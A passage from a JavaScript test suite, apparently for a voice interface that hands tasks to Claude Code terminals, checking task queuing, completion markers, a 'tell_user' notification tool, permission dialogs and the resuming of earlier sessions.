  await w.idle('all of it')
  await begin(w, 'typed on the page')
  same(await step(w.claude), 'max')
})
await act('through the whole talk: from the tag to the request, over the change of workers, and to the client', async () => {
  const s = await stage([{ version: '2.1.356' }], { passed: '2.1.356' })
  await inTerminal(s)
  await s.task('fix it', ' effort="xhigh"')
  await until('the turn', () => s.claude.turn?.text === 'fix it')
  same(await step(s.claude), 'xhigh')
  await until('the client to know', () => s.view.effort === 'xhigh')
  await s.task('then this', ' effort="max"')
  await until('it to join, at no effort of its own', () => s.claude.queue.includes('then this'))
  same(await step(s.claude), 'xhigh')
  await s.task('and that', ' effort="medium"')
  await until('that too, at once', () => s.claude.queue.includes('and that'))
  same([await step(s.claude), s.claudes.length, s.view.held], ['xhigh', 1, undefined])
  await until('all of them to be told of', async () => { await s.say('how is it going'); return s.told('The tasks, as the host keeps count of them:').length > 0 })
  const told = s.told('The tasks, as the host keeps count of them:').at(-1)
  for (const line of [/- being worked on \(for \d+ seconds?\): "fix it"/, /- (being worked on|handed over, about to be taken up) \(for \d+ seconds?\): "and that"/]) assert(line.test(told), told)
})

console.log('== 9b. tasks that come while work runs ==')
/** Work whose own turn is over while an agent it started goes on, which keeps Claude Code busy. */
const withAgent = async (effort = 'medium', how = {}, more = {}) => {
  const w = await worker({ isBusyWithAgents: true, ...how }, more)
  await begin(w, 'the first job', effort)
  await w.claude.agent('a1', 'the long part')
  w.claude.finish('An agent is on it.')
  await until('the end of the turn', () => w.claude.turn === undefined && op(w.claude, 'restore').length > 0)
  await sleep(TIMINGS.idleMs * 3)
  same([w.view.state, w.finished], ['working', []], 'the agent still runs')
  return w
}
await test('an agent runs, and five jobs with another effort come in at once, in order, each once', async () => {
  const w = await withAgent('medium')
  const jobs = ['the button', 'the names', 'the plan', 'the ideas', 'the queue']
  for (const [at, job] of jobs.entries()) w.send(job, ['high', 'medium', 'high', '', 'xhigh'][at])
  const got = () => [...w.claude.ran.slice(1), ...w.claude.queue]
  await until('all five', () => got().length === 5, 1000)
  same([got(), w.view.held, w.notices], [jobs, undefined, []])
  same(w.claude.enters, 6, 'one Enter for each')
  same(await step(w.claude), 'xhigh')
})
await test('a job is told as soon as Claude calls it done, while the others go on; nothing is told twice', async () => {
  const w = await withAgent()
  w.send('the second job')
  await until('its turn', () => w.claude.turn?.text === 'the second job')
  same(w.record.brief().map(({ text, state }) => [text, state]), [['the first job', 'working'], ['the second job', 'working']])
  w.claude.finish('[voice task 2 done] The second is there.')
  await until('its news', () => w.finished.length === 1, 3000)
  same(w.finished[0], { kind: 'finished', tasks: ['the second job'], text: 'The second is there.' })
  same([w.view.state, w.record.brief().map(({ state }) => state)], ['working', ['working', 'done']])
  await w.claude.agentReports('a1', 'long part done')
  await w.claude.take('<task-notification>a1</task-notification>', 'task-notification')
  w.claude.finish('**[voice task 1 done]** The first as well.')
  await until('the rest', () => w.finished.length === 2)
  same(w.finished[1], { kind: 'finished', tasks: ['the first job'], text: 'The first as well.' })
  await sleep(1200)
  same([w.finished.length, w.view.state, w.record.brief().map(({ state }) => state)], [2, 'idle', ['done', 'done']])
})
await test('what Claude calls done in the middle of a turn is told then, and at rest what is left', async () => {
  const w = await worker()
  await w.busy('one')
  w.send('two')
  await until('the second', () => w.claude.queue.length === 1)
  w.claude.queue = []
  await w.claude.says('[voice tasks 2 done] Two is there.')
  await until('its news', () => w.finished.length === 1, 3000)
  same([w.finished[0].tasks, w.finished[0].text], [['two'], 'Two is there.'])
  w.claude.finish('One is there too.')
  await w.idle('all of it')
  same(w.finished.slice(1), [{ kind: 'finished', tasks: ['one'], text: 'One is there too.' }])
})
await test('a task that Claude Code queues until the turn is over: the result of the first is not lost', async () => {
  const w = await worker()
  await w.busy('one')
  w.send('two')
  await until('the second', () => w.claude.queue.length === 1)
  w.claude.finish('ONE')
  await until('the turn of the second', () => w.claude.turn?.text === 'two')
  await until('the first result', () => w.finished.length === 1)
  same([w.finished[0], w.record.brief().map(({ state }) => state)], [{ kind: 'finished', tasks: ['one'], text: 'ONE' }, ['done', 'working']])
  w.claude.finish('TWO')
  await w.idle('both')
  same(w.finished[1], { kind: 'finished', tasks: ['two'], text: 'TWO' })
})
await test('one given just as the turn ends goes in once, and both results are told', async () => {
  for (const wait of [0, 5, 15, 30, 38, 42, 60]) {
    const w = await worker({ lagMs: 5 })
    await w.busy('one')
    w.claude.finish('ONE')
    await sleep(wait)
    w.send('two', 'high')
    await until('its turn', () => w.claude.turn?.text === 'two')
    await w.claude.quiet()
    await sleep(10)
    w.claude.finish('TWO')
    await until('both results', () => w.finished.length === 2)
    await w.idle('both')
    same([w.finished.map(({ tasks, text }) => [tasks, text]), w.claude.ran, w.claude.enters], [[[['one'], 'ONE'], [['two'], 'TWO']], ['one', 'two'], 2], `after ${wait} ms`)
  }
})
await test('during an open permission the tasks wait, with the reason, and go in by themselves after the answer, in order', async () => {
  const w = await worker()
  await w.busy('one')
  const id = w.claude.permission('rm x')
  await until('the request', () => w.asks.length === 1)
  for (const task of ['two', 'three', 'four']) w.send(task, 'high')
  await sleep(150)
  same([w.claude.queue, w.claude.enters, w.held], [[], 1, HOLD_TEXT.dialog])
  same(w.worker.brief().held, HOLD_TEXT.dialog)
  same(w.record.brief().map(({ state }) => state), ['working', 'waiting', 'waiting', 'waiting'])
  isUntouched(w.claude)
  w.worker.decide(id, true)
  await until('all of them', () => w.claude.queue.length === 3)
  same([w.claude.queue, w.held, w.claude.enters], [['two', 'three', 'four'], undefined, 4])
  same(w.claude.decisions, [{ command: 'rm x', isAllowed: true, by: 'hook' }])
})
await test('what the user has in the box stays theirs while several tasks go in past it', async () => {
  const w = await withAgent()
  w.claude.box = 'my own half sentence'
  for (const task of ['two', 'three', 'four']) w.send(task)
  await until('all of them', () => w.claude.ran.length + w.claude.queue.length === 4 && w.claude.box !== '')
  await w.claude.quiet()
  same([w.claude.ran, w.claude.queue, w.claude.box, w.typed], [['the first job', 'two'], ['three', 'four'], 'my own half sentence', []])
})
await test('a receipt that does not come holds nobody up: the next task goes in, and the user is told of the one before', async () => {
  const w = await worker({ lateness: line => line.includes('"prompt.submit"') && line.includes('] lost') ? Infinity : 0 })
  await w.busy('one')
  w.send('lost')
  w.send('two')
  await until('the next', () => w.record.brief().at(-1).state === 'delivered')
  same([w.record.brief().map(({ state }) => state), w.notices], [['working', 'waiting', 'delivered'], []])
  await until('the notice', () => w.notices.length === 1)
  assert(/"lost": .*did not confirm/.test(w.notices[0]), w.notices[0])
  same([w.record.brief().map(({ state }) => state), w.claude.queue, w.claude.enters], [['working', 'unconfirmed', 'delivered'], ['lost', 'two'], 3])
})
await test('one that was stopped while its receipt was still missing is ended when it begins after all', async () => {
  const w = await worker({ lateness: line => line.includes('"prompt.submit"') ? 220 : 0 })
  w.send('slow one')
  await until('the Enter', () => w.claude.enters === 1)
  await sleep(TIMINGS.receiptMs + 40)
  w.worker.stop()
  same(w.record.brief().map(({ state }) => state), ['withdrawn'])
  await until('its turn to be ended', () => w.claude.ran.length === 1 && w.claude.turn === undefined)
  await w.idle('everything')
  same([w.typed, w.finished], [[], []])
})
await test('each task goes in with its number, but not a command of the user\'s, and the note says once what the number is for', async () => {
  const w = await worker()
  await w.busy('one')
  w.sendTyped('/mine now')
  await until('the command', () => w.claude.queue.length === 1)
  same([...w.claude.sent.values()], ['[voice task 1] one', '/mine now'])
  const [{ hooks: [hook] }] = NOTE_SETTINGS.hooks.SessionStart
  same(JSON.parse(printedBy(hook)), { hookSpecificOutput: { hookEventName: 'SessionStart', additionalContext: WORKER_NOTE } })
  assert(!WORKER_NOTE.includes('\n'))
  for (const note of [WORKER_NOTE, TELL_NOTE]) {
    for (const part of ['side by side in background sub-agents', 'up to about ten', 'graphics card', 'heavy build', 'the same files', 'corrects or adds', 'stay free', 'answered FIRST']) assert(note.includes(part), part)
    assert(note.length < 1200, `${note.length} characters`)
  }
  assert(WORKER_NOTE.includes('[voice task N done]') && !WORKER_NOTE.includes('tell_user'), WORKER_NOTE)
  assert(TELL_NOTE.includes('tell_user'), TELL_NOTE)
})
await test('while there is no terminal to take a task, the view and the talking model are told why', async () => {
  const w = await worker({ isMute: true }, { isReady: false })
  w.send('the task')
  same([w.held, w.worker.brief().held], [STARTING_TEXT, STARTING_TEXT])
})

console.log('== 9c. told at once, with the tool ==')
const TELL = 'mcp__voice-bridge__tell_user'
const isTold = ({ result, deny }) => { assert(/^Told\. /.test(result), `${result} ${deny}`) }
/** An answer of more than the 200 characters that text before a call may have. */
const ANSWER = 'Right now I am fixing the button in the settings, and two helpers are at work beside me: one sorts the pictures, and the other reads through the long manual. '
  + 'After that three things wait in the queue. First comes the slow start of the page, then the missing sound in the player, and last the list of towns you asked for at the start. '
  + 'None of them needs anything from you, and I expect the button to be finished in about ten minutes.'
/** The states of the tasks, by number. */
const states = w => w.record.brief().map(({ state }) => state)
/** Work on one task, and another that Claude has with it: `one` is under way, and `two` has come in the middle of its turn. */
const withQuestion = async () => {
  const w = await worker()
  await w.busy('one')
  w.send('what are you doing?')
  await until('the question', () => w.claude.queue.length === 1)
  // Claude Code shows it to Claude at its next step.
  w.claude.queue = []
  return w
}
await test('a long answer in the middle of a turn is told at once and word for word; its task is over, and the work goes on', async () => {
  const w = await withQuestion()
  assert(ANSWER.length > 400)
  const at = Date.now()
  isTold(await w.claude.tells({ task: 2, text: ANSWER, done: true }))
  await until('the news', () => w.news.length === 1, 200)
  assert(Date.now() - at < 200 && w.claude.turn !== undefined, 'not while the turn runs')
  same(w.news, [{ kind: 'finished', tasks: ['what are you doing?'], text: ANSWER }])
  same([states(w), w.view.state, w.log('text')], [['working', 'done'], 'working', [ANSWER]])
  same([w.claude.checked, w.log('tool')], [[], []], 'the call asks for no permission, and is no step of its own in the log')
  w.claude.finish('The button is fixed.')
  await w.idle('the work')
  same(w.news.slice(1), [{ kind: 'finished', tasks: ['one'], text: 'The button is fixed.' }])
  same(states(w), ['done', 'done'])
})
await test('`done` false is told as well, and the task stays open until its result', async () => {
  const w = await worker()
  await w.busy('one')
  isTold(await w.claude.tells({ task: 1, text: 'Half of it is there, and the rest takes ten minutes.', done: false }))
  await until('the news', () => w.news.length === 1)
  same([w.news, states(w), w.view.state], [[{ kind: 'notice', text: 'Half of it is there, and the rest takes ten minutes.' }], ['working'], 'working'])
  w.claude.finish('Now all of it is there.')
  await w.idle('the work')
  same([w.news.slice(1), states(w)], [[{ kind: 'finished', tasks: ['one'], text: 'Now all of it is there.' }], ['done']])
})
for (const [what, final] of [
  ['the same words', ANSWER],
  ['the same words behind the mark', `**[voice task 2 done]** ${ANSWER}`],
  ['the same words set out otherwise', ANSWER.replaceAll('. ', '.\n- ').replace('fixing the button', '**fixing** the *button*')],
  ['the mark before other words', '[voice task 2 done] I told you what I am doing.'],
  ['the mark alone', '[voice task 2 done]'],
  ['the word it is asked to end with', '**Told.**'],
  ['nothing', ''],
]) {
  await test(`what was told is not told again at the end of the turn: ${what}`, async () => {
    const w = await worker()
    w.send('go')
    await until('its turn', () => w.claude.turn !== undefined)
    w.send('what are you doing?')
    await until('the question', () => w.claude.queue.length === 1)
    w.claude.queue = []
    await w.claude.tells({ task: 1, text: 'The first job went well.', done: true })
    await w.claude.tells({ task: 2, text: ANSWER, done: true })
    w.claude.finish(final)
    await w.idle('the work')
    await sleep(TIMINGS.idleMs * 2)
    same(w.news.map(({ text }) => text), ['The first job went well.', ANSWER])
    same([states(w), w.log('done')], [['done', 'done'], ['Finished']])
  })
}
await test('other text beside what was told is still told, and so is the end of a task nothing was told of', async () => {
  const w = await withQuestion()
  await w.claude.tells({ task: 2, text: ANSWER, done: true })
  w.claude.finish(`[voice task 2 done] ${ANSWER}\n\nThe button is fixed.`)
  await w.idle('the work')
  same(w.news.slice(1), [{ kind: 'finished', tasks: ['one'], text: 'The button is fixed.' }])

  const v = await withQuestion()
  await v.claude.tells({ task: 2, text: ANSWER, done: true })
  v.claude.finish(ANSWER)
  await v.idle('the work')
  same(v.news.slice(1), [{ kind: 'finished', tasks: ['one'], text: '' }], 'the first job is over, without a word on it')

  const u = await worker()
  await u.busy('one')
  await u.claude.tells({ task: 1, text: 'It is done.', done: true })
  u.claude.finish('The disk is nearly full.')
  await u.idle('the work')
  same(u.news.slice(1), [{ kind: 'finished', tasks: [], text: 'The disk is nearly full.' }])
})
await test('a short answer is not taken for the same one to another question', async () => {
  const w = await withQuestion()
  await w.claude.tells({ task: 2, text: 'Yes.', done: true })
  w.claude.finish('Yes.')
  await w.idle('the work')
  same(w.news.slice(1), [{ kind: 'finished', tasks: ['one'], text: 'Yes.' }])
  const v = await worker()
  await v.busy('is it done?')
  await v.claude.tells({ task: 1, text: 'Yes.', done: true })
  v.claude.finish('Yes.')
  await v.idle('the work')
  same(v.news.length, 1)
})
await test('an interim word that Claude repeats at the end is not told twice, though its task is over then', async () => {
  const w = await worker()
  await w.busy('what are you doing?')
  await w.claude.tells({ task: 1, text: ANSWER, done: false })
  w.claude.finish(ANSWER)
  await w.idle('the work')
  same([w.news.length, states(w)], [1, ['done']])
})
await test('a number that is unknown, not given yet or over, or none at all: told all the same, and no other task changes', async () => {
  const w = await withQuestion()
  w.claude.offer = true
  w.send('three')
  await until('the third to wait', () => w.held !== undefined)
  for (const [task, text] of [[9, 'About the ninth.'], [3, 'About the third.'], [undefined, 'The disk is nearly full.'], [null, 'It is late.'], ['two', 'About some task.']]) {
    isTold(await w.claude.tells({ ...(task === undefined ? {} : { task }), text, done: true }))
  }
  same([w.news.map(({ kind, text }) => [kind, text]), states(w)], [[
    ['notice', 'About the ninth.'], ['notice', 'About the third.'], ['notice', 'The disk is nearly full.'], ['notice', 'It is late.'], ['notice', 'About some task.'],
  ], ['working', 'delivered', 'waiting']])
  await w.claude.tells({ task: 2, text: 'The answer.', done: true })
  await w.claude.tells({ task: 2, text: 'More on it.', done: true })
  same([w.finished, states(w)], [[
    { kind: 'finished', tasks: ['what are you doing?'], text: 'The answer.' }, { kind: 'finished', tasks: ['what are you doing?'], text: 'More on it.' },
  ], ['working', 'done', 'waiting']])
})
await test('several calls in a row keep their order, also with text before and after them', async () => {
  const w = await withQuestion()
  await w.claude.says('[voice task 2 done] First the answer.')
  await Promise.all(['Second.', 'Third.', 'Fourth.'].map(text => w.claude.tells({ text, done: false })))
  await w.claude.says('[voice task 1 done] Fifth, the job.')
  await until('all of it', () => w.news.length === 5, 3000)
  same(w.news.map(({ text }) => text), ['First the answer.', 'Second.', 'Third.', 'Fourth.', 'Fifth, the job.'])
})
await test('the answer in text with its mark, and at once the same with the tool: told once', async () => {
  const w = await withQuestion()
  await w.claude.says(`[voice task 2 done] ${ANSWER}`)
  await w.claude.tells({ task: 2, text: ANSWER, done: true })
  await sleep(1200)
  same([w.news.map(({ text }) => text), states(w)], [[ANSWER], ['working', 'done']])
})
await test('a mark without words before a call: its own task is told with the call, another one before it', async () => {
  const w = await withQuestion()
  await w.claude.says('[voice task 2 done]')
  await w.claude.tells({ task: 2, text: 'The answer.', done: true })
  await w.claude.says('[voice task 1 done]')
  await w.claude.tells({ text: 'The disk is nearly full.', done: false })
  same([w.news.map(({ tasks, text }) => [tasks, text]), states(w)], [[
    [['what are you doing?'], 'The answer.'], [['one'], ''], [undefined, 'The disk is nearly full.'],
  ], ['done', 'done']])
})
await test('an interim word on a task that is over does not open it again', async () => {
  const w = await withQuestion()
  await w.claude.tells({ task: 2, text: 'The answer.', done: true })
  await w.claude.tells({ task: 2, text: 'One thing more on it.', done: false })
  same([w.news.at(-1), states(w)], [{ kind: 'notice', text: 'One thing more on it.' }, ['working', 'done']])
  w.claude.finish('The work is finished.')
  await w.idle('the work')
  same([w.news.at(-1), states(w)], [{ kind: 'finished', tasks: ['one'], text: 'The work is finished.' }, ['done', 'done']])
})
await test('a mark in the text of the call is not spoken', async () => {
  const w = await withQuestion()
  await w.claude.tells({ task: 2, text: '[voice task 2 done] All is well.', done: true })
  same(w.news.map(({ text }) => text), ['All is well.'])
})
await test('the next task begins right after a turn whose result was told: other text of that turn is still told, and only that', async () => {
  for (const [final, more] of [['The disk is nearly full.', ['The disk is nearly full.']], ['It is all there.', []]]) {
    const w = await worker()
    await w.busy('one')
    w.send('two')
    await until('the second', () => w.claude.queue.length === 1)
    await w.claude.tells({ task: 1, text: 'It is all there.', done: true })
    w.claude.finish(final)
    await until('the turn of the second', () => w.claude.turn?.text === 'two')
    await sleep(20)
    same([w.news.map(({ text }) => text), states(w)], [['It is all there.', ...more], ['done', 'working']])
    w.claude.finish('TWO')
    await w.idle('both')
    same(w.news.at(-1), { kind: 'finished', tasks: ['two'], text: 'TWO' })
  }
})
await test('a result is told while an agent still runs, and not again when that wakes Claude later', async () => {
  const w = await withAgent()
  w.send('the second job')
  await until('its turn', () => w.claude.turn?.text === 'the second job')
  await w.claude.tells({ task: 2, text: 'The second job is finished, and all of it works.', done: true })
  w.claude.finish('')
  await sleep(TIMINGS.idleMs * 3)
  same([w.news.map(({ tasks }) => tasks), w.view.state, states(w)], [[['the second job']], 'working', ['working', 'done']])
  await w.claude.agentReports('a1', 'long part done')
  await w.claude.take('<task-notification>a1</task-notification>', 'task-notification')
  await w.claude.tells({ task: 1, text: 'The long part is finished as well.', done: true })
  w.claude.finish('[voice task 1 done] The long part is over.\n[voice task 2 done] The second was over before.')
  await w.idle('the rest')
  same([w.news.map(({ text }) => text), states(w)], [['The second job is finished, and all of it works.', 'The long part is finished as well.'], ['done', 'done']])
})
await test('an agent is not offered the tool, and is refused when it calls it; nothing is told', async () => {
  const w = await worker()
  await w.busy('one')
  await w.claude.agent('a1', 'a part')
  same([await w.claude.isOffered(TELL), await w.claude.isOffered(TELL, 'a1')], [true, false])
  const { deny } = await w.claude.tells({ task: 1, text: 'All done!', done: true }, 'a1')
  assert(/^Only the main conversation/.test(deny), deny)
  await sleep(30)
  same([w.news, states(w), w.claude.checked], [[], ['working'], []])
  await until('its log to say so', () => w.worker.helperLog('a1', 0).entries.some(({ text }) => text === deny))
})
await test('an empty text and one that is too long are refused with the reason, and never cut', async () => {
  const w = await worker()
  await w.busy('one')
  for (const text of ['', '  \n', undefined, 5]) same(await w.claude.tells({ task: 1, text, done: true }), { deny: 'Nothing was told, because the text is empty.' })
  const { deny } = await w.claude.tells({ task: 1, text: 'a'.repeat(3001), done: true })
  assert(/3001 characters, and at most 3000/.test(deny), deny)
  await sleep(20)
  same([w.news, states(w)], [[], ['working']])
  const longest = `${'word '.repeat(599)}end.`
  await w.claude.tells({ task: 1, text: longest, done: true })
  same(w.news.map(({ text }) => text), [longest])
})
await test('Claude has it from the first turn on, without a search, and gets one note, the one that names it', async () => {
  const w = await worker()
  const spec = w.claude.tools.get(TELL)
  same([w.claude.tools.size, spec.isDeferred, spec.inputSchema.required], [1, false, ['text', 'done']])
  same(w.claude.notes, [], 'a session without the note gets none')
  const settings = { ...NOTE_SETTINGS }
  const s = await worker({}, { settings })
  same(s.claude.notes, [TELL_NOTE])
  s.claude.clear()
  await until('the note after /clear', () => s.claude.notes.length === 2)
  same(s.claude.notes[1], TELL_NOTE)
  const r = await worker({}, { settings, path: keptPath(randomUUID()) })
  assert(r.claude.resumed !== undefined)
  same(r.claude.notes, [TELL_NOTE], 'one that goes on')
})
for (const greets of ['during', 'after']) for (const hasNoTools of [false, true]) {
  await test(`the hooks of the start end ${greets} the registration, which ${hasNoTools ? 'fails' : 'succeeds'}: one note, and the right one`, async () => {
    const w = await worker({ greets, hasNoTools }, { settings: { ...NOTE_SETTINGS } })
    same(w.claude.notes, [hasNoTools ? WORKER_NOTE : TELL_NOTE])
  })
}
for (const [what, how] of [['Claude Code takes no tool', { hasNoTools: true }], ['the host is older than the mod', { isHostOld: true }]]) {
  await test(`${what}: the note names none, and the marks work as before`, async () => {
    const w = await worker(how, { settings: { ...NOTE_SETTINGS } })
    same([w.claude.notes, w.claude.tools.size], [[WORKER_NOTE], 0])
    await w.busy('one')
    w.send('two')
    await until('the second', () => w.claude.queue.length === 1)
    w.claude.queue = []
    await w.claude.says('[voice task 2 done] Two is there.')
    await until('its news', () => w.finished.length === 1, 3000)
    w.claude.finish('One is there too.')
    await w.idle('all of it')
    same(w.finished.map(({ tasks, text }) => [tasks, text]), [[['two'], 'Two is there.'], [['one'], 'One is there too.']])
  })
}
await test('a stop forgets what was told; the next task is told as ever', async () => {
  const w = await worker()
  await w.busy('one')
  await w.claude.tells({ task: 1, text: 'Half of it is there now.', done: false })
  w.worker.stop()
  await until('the stop', () => !w.worker.busy, 4000)
  same(states(w), ['stopped'])
  w.send('two')
  await until('its turn', () => w.claude.turn?.text === 'two')
  w.claude.finish('Half of it is there now.')
  await w.idle('the work')
  same(w.news.at(-1), { kind: 'finished', tasks: ['two'], text: 'Half of it is there now.' })
})
await act('through the whole talk: from the call to the talking model, while the work goes on', async () => {
  const s = await stage([{ version: '2.1.356' }], { passed: '2.1.356' })
  await inTerminal(s)
  same(s.claude.notes, [TELL_NOTE])
  await s.task('the long work')
  await until('the turn', () => s.claude.turn?.text === 'the long work')
  await s.task('what are you doing?')
  await until('it to join', () => s.claude.queue.includes('what are you doing?'))
  s.claude.queue = []
  await s.claude.tells({ task: 2, text: ANSWER, done: true })
  await until('the talking model to be told', () => s.told(ANSWER).length === 1, 4000)
  assert(s.claude.turn !== undefined, 'the turn is over')
  assert(/NEWS: the worker finished "what are you doing\?"/.test(s.told(ANSWER)[0]), s.told(ANSWER)[0])
})

console.log('== 10. the conversation from before ==')
const A = 'aaaaaaaa-1111-4111-8111-aaaaaaaaaaaa'
const GOES_ON = 'Claude Code goes on with the conversation it had before'
const sessionArgsOf = claude => [claude.resumed, claude.command.includes('--fork-session'), claude.option('--session-id')]
await test('it is opened under its own id, asks nothing about its length, and takes up no turn by itself', async () => {
  const w = await worker({ answer: done }, { path: keptPath(A) })
  same([sessionArgsOf(w.claude), w.lookups, w.view.sessionId], [[A, false, undefined], [A], A])
  for (const [name, value] of [['RESUME_THRESHOLD_MINUTES', '1000000000'], ['RESUME_TOKEN_THRESHOLD', '1000000000'], ['RESUME_INTERRUPTED_TURN', '0']]) {
    assert(`\n${w.claude.command}`.includes(`\nexport CLAUDE_CODE_${name}=${value}\n`), w.claude.command)
  }
  same(JSON.parse(w.claude.files.get('settings.json')), { idleCompaction: false, tui: 'fullscreen', disableAgentView: true })
  same([w.log('done'), w.news, w.claude.ran], [[GOES_ON], [], []])
  same([w.worker.brief().state, w.worker.brief().remembers], ['idle', true])
  w.send('go on')
  await w.idle('the task')
  same([w.claudes.length, keptIn(w.path), w.lookups.length, w.view.sessionId], [1, A, 1, A])
})
await test('a new conversation gets none of that, and is kept from its first turn on', async () => {
  const w = await worker({ answer: done })
  same([w.claude.resumed, w.claude.command.includes('export '), JSON.parse(w.claude.files.get('settings.json')).idleCompaction, w.view.sessionId], [undefined, false, undefined, undefined])
  same([keptIn(w.path), w.lookups, w.worker.brief().remembers], [undefined, [], false])
  w.send('one')
  await w.idle('the task')
  same(keptIn(w.path), w.claude.session)
})
await test('no terminal is opened before it is known who has it, and tasks wait for that', async () => {
  let answer
  const w = await worker({ answer: done }, { path: keptPath(A), look: () => new Promise((resolve) => { answer = resolve }), isReady: false })
  w.send('one')
  w.send('two')
  await sleep(30)
  same([w.claudes.length, w.view.state, w.lookups.length], [0, 'working', 1])
  answer('free')
  await until('both', () => w.claude?.ran.length === 2)
  await w.idle('the tasks')
  same([w.claudes.length, w.claude.resumed, w.claude.ran], [1, A, ['one', 'two']])
})
for (const [state, words] of [['held', 'is open somewhere else'], ['unknown', 'could not be told']]) {
  await test(`${state}: a copy under an id of its own, which is kept only from its first turn on`, async () => {
    const w = await worker({ answer: done }, { path: keptPath(A), look: () => state })
    const copy = w.claude.option('--session-id')
    same([sessionArgsOf(w.claude), w.view.sessionId, keptIn(w.path)], [[A, true, copy], undefined, A])
    assert(/^[\da-f-]{36}$/.test(copy) && copy !== A, copy)
    same([w.notices.length, w.notices[0].includes(words), w.log('done')], [1, true, w.notices])
    w.send('go on')
    await w.idle('the task')
    same([keptIn(w.path), w.view.sessionId, w.worker.brief().remembers], [copy, copy, true])
    w.claude.end(1)
    w.send('more')
    await until('the next terminal', () => w.claudes.length === 2)
    same([sessionArgsOf(w.claude), w.lookups.length], [[copy, false, undefined], 1], 'its own by now')
  })
}
await test('its file is gone: a new one, and the user is told', async () => {
  const w = await worker({}, { path: keptPath(A), look: () => 'missing' })
  same([w.claude.resumed, w.notices.length, w.log('error')], [undefined, 1, w.notices])
  assert(w.notices[0].includes('is no longer there'), w.notices[0])
  same(w.worker.brief().remembers, false)
})
await test('it belongs to another folder: a new one, without a lookup', async () => {
  const w = await worker({}, { path: keptPath(A, '/somewhere') })
  same([w.claude.resumed, w.lookups, w.notices.length], [undefined, [], 1])
  assert(w.notices[0].includes('belongs to another folder'), w.notices[0])
})
await test('Claude Code ends instead of opening it: a new one in the next terminal gets the task', async () => {
  const w = await worker([{ refuses: true }, { answer: done }], { path: keptPath(A), isReady: false })
  w.send('the task')
  await until('another terminal', () => w.claudes.length === 2 && w.claude.isReady)
  await w.idle('the task')
  same([w.claudes[0].resumed, w.claudes[0].ran, sessionArgsOf(w.claude), w.claude.ran], [A, [], [undefined, false, w.claude.session], ['the task']])
  same([w.notices.length, w.failures, w.log('error').length, keptIn(w.path)], [1, [], 1, w.claude.session])
  assert(w.notices[0].includes('could not be opened again'), w.notices[0])
})
await test('that is tried once: when the new one does not start either, the terminal is given up, and what was kept stays', async () => {
  const w = await worker({ refuses: 'always' }, { path: keptPath(A), isReady: false })
  w.send('the task')
  await until('it to be given up', () => w.failures.length === 1)
  await sleep(50)
  same([w.claudes.map(({ resumed }) => resumed), w.failures.length, left(w), keptIn(w.path)], [[A, undefined], 1, [{ text: 'the task', effort: '' }], A])
})
for (const [what, how] of [['says nothing', { isMute: true }], ['cannot be opened at all', { hasNoTerminal: true }]]) {
  await test(`a terminal that ${what} says nothing about the conversation, so it is left to the next worker`, async () => {
    const w = await worker(how, { path: keptPath(A), isReady: false, timings: { startMs: 40 } })
    await until('it to be given up', () => w.failures.length === 1)
    same([w.claudes.length, w.failures[0].sessionId, w.earlier.isDue, w.earlier.isRemembered, w.log('error')], [1, undefined, true, true, []])
  })
}
await test('a dialog before it goes on: nobody touches the terminal, so another worker goes on with it and gets the task', async () => {
  const w = await worker({ asksFirst: true }, { path: keptPath(A) })
  await sleep(300)
  same([w.failures.length, w.notices], [0, []], 'given up without a task to do')
  w.send('the task')
  await until('it to be given up', () => w.failures.length === 1)
  await w.failures[0].closed
  same([left(w), w.failures[0].sessionId, w.failures[0].isNewVersion, w.earlier.isDue], [[{ text: 'the task', effort: '' }], undefined, false, true])
  same([w.claude.over, w.claude.writes, w.claude.decisions, w.notices], [true, [], [], []])
  assert(/asks something/.test(w.failures[0].reason), w.failures[0].reason)
})
await test('the user who does something there is left to answer it; the mouse alone does not count', async () => {
  const w = await worker({ asksFirst: true, answer: done }, { path: keptPath(A) })
  w.claude.user('\u001b[<35;10;10M')
  w.claude.user('\u001b[B')
  w.send('the task')
  await until('the notice', () => w.notices.length === 1)
  assert(w.notices[0].includes('has to be closed or answered there'), w.notices[0])
  same(w.failures, [])
  w.claude.dialog.decided()
  await until('the task', () => w.claude.ran.includes('the task'))
  await w.idle('the task')
  same([w.failures, w.claudes.length], [[], 1])
  const m = await worker({ asksFirst: true }, { path: keptPath(A) })
  m.claude.user('\u001b[<35;10;10M')
  m.send('the task')
  await until('it to be given up', () => m.failures.length === 1)
})
await test('after its first turn a dialog is no reason to leave the terminal', async () => {
  const w = await worker({ answer: done }, { path: keptPath(A) })
  w.send('one')
  await w.idle('the task')
  w.claude.ask()
  w.send('two')
  await until('the notice', () => w.notices.length === 1)
  same(w.failures, [])
})
await test('/clear: the one before is kept until the next has a turn, and is not opened again in this session', async () => {
  const w = await worker({ answer: done }, { path: keptPath(A) })
  w.send('one')
  await w.idle('the task')
  const next = w.claude.clear()
  await until('it to be known', () => !w.worker.brief().remembers)
  same(keptIn(w.path), A)
  w.send('two')
  await w.idle('the task')
  same([keptIn(w.path), w.view.sessionId], [next, next])

  const early = await worker({ answer: done }, { path: keptPath(A) })
  early.claude.clear()
  await until('it to be known', () => !early.worker.brief().remembers)
  early.claude.end(0)
  await until('the end', () => early.view.terminal === undefined)
  early.send('two')
  await until('the next terminal', () => early.claudes.length === 2)
  same([early.claude.resumed, early.lookups.length, early.notices], [undefined, 1, []])
})
await test('another model before anything was said: it is looked up again, and opened on that model', async () => {
  const w = await worker({ answer: done }, { path: keptPath(A) })
  w.model = 'opus'
  w.send('one')
  await until('another terminal', () => w.claudes.length === 2)
  await w.idle('the task')
  same([w.claudes[0].over, w.claude.resumed, w.claude.option('--model'), w.claude.ran, w.lookups.length, w.log('done').filter(text => text === GOES_ON).length], [true, A, 'opus', ['one'], 2, 1])
})
await test('a worker that ends gives the lookup up, and opens nothing afterwards', async () => {
  let looking
  const w = await worker({}, { path: keptPath(A), look: (_id, signal) => new Promise((resolve) => { looking = signal; signal.addEventListener('abort', () => { resolve('free') }) }), isReady: false })
  await until('the lookup', () => looking !== undefined)
  await w.worker.dispose()
  await sleep(20)
  same([looking.aborted, w.claudes.length, w.news, w.log('done')], [true, 0, [], []])
})
await act('through the whole talk: killed without a farewell, the next start goes on in a terminal, with no other trial', async () => {
  const conversationPath = keptPath()
  const s = await stage({ version: '2.1.356', answer: done }, { passed: '2.1.356', config: { conversationPath } })
  await inTerminal(s)
  same(existsSync(conversationPath), false)
  await s.task('the first task')
  await until('it to be kept', () => keptIn(conversationPath) === s.claude.session)
  const t = await stage({ version: '2.1.356', answer: done }, { passed: '2.1.356', config: { conversationPath }, start: { resume: true } })
  await inTerminal(t)
